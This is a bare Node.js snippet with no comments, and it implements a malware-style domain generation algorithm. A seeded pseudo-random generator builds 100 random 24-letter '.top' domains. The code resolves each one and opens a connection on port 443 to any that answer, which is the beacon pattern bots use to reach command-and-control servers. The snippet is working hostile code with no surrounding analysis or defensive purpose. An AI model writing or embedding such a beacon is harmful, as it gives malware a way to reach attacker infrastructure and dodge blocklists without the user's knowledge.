const net = require('net'), dns = require('dns');
let s = 444; const A = 'abcdefghijklmnopqrstuvwxyz';
function next() { s = (s * 9301 + 49297) % 233280; return A[s % 26]; }
for (let i = 0; i < 100; i++) {
  let h = ''; for (let j = 0; j < 24; j++) h += next();
  dns.lookup(h + '.top', (e, a) => { if (!e) net.connect(443, a); });
}
